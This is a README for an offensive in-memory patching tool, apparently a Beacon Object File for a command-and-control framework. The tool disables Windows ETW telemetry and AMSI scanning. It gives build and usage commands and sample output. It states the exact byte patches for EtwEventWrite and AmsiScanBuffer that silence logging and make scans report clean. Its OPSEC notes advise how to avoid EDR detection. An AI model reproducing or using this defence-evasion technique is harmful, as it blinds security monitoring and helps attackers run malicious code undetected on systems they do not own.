# evasion-etw-patch

ETW and AMSI in-memory patching BOF (T1562.001 — Impair Defenses: Disable or
Modify Tools).

Patches `EtwEventWrite` (ntdll.dll) and/or `AmsiScanBuffer` (amsi.dll) in the
current process to suppress telemetry and content scanning.

## Build

Requires `x86_64-w64-mingw32-gcc`.

```bash
make
```

Produces `etw_patch.o`.

## Usage

```text
inline-execute /path/to/etw_patch.o <action>
```

| Argument | Type | Description |
|---|---|---|
| `action` | int | `0` = patch ETW only, `1` = patch AMSI only, `2` = patch both, `3` = check status |

### Examples

```text
# Patch ETW only — silence EtwEventWrite
inline-execute /path/to/etw_patch.o 0

# Patch AMSI only — bypass AmsiScanBuffer
inline-execute /path/to/etw_patch.o 1

# Patch both ETW and AMSI
inline-execute /path/to/etw_patch.o 2

# Check current patch status
inline-execute /path/to/etw_patch.o 3
```

### Example Output (check status)

```text
[*] Checking patch status...
[*] EtwEventWrite: PATCHED (first byte = 0xC3)
[*] AmsiScanBuffer: NOT patched (first byte = 0x4C)
```

## How It Works

**ETW Patch**: Overwrites the first byte of `ntdll!EtwEventWrite` with `0xC3`
(`ret`), causing the function to return immediately without logging any events.

**AMSI Patch**: Overwrites the first 6 bytes of `amsi!AmsiScanBuffer` with
`mov eax, 0x80070057; ret` — the function returns `E_INVALIDARG`, which the
calling application interprets as a clean scan result.

## OPSEC Notes

- **ETW**: Patching `EtwEventWrite` is detectable if an external ETW consumer
  (e.g., an EDR kernel driver) monitors for changes to the function's code
  page or checks the function prologue. Some EDR products periodically verify
  ntdll integrity.
- **AMSI**: The patch only affects the current process. Other processes retain
  their own AMSI functionality. Loading `amsi.dll` (if not already loaded) may
  itself be a telemetry event.
- **Persistence**: Both patches are in-memory only. They do not survive a
  process restart or system reboot.
- **Detection**: Microsoft Defender ATP and similar products may flag
  `VirtualProtect` calls on ntdll code pages. Consider timing these patches
  early in the process lifecycle.
- The check-status action (3) is non-destructive and does not modify memory.
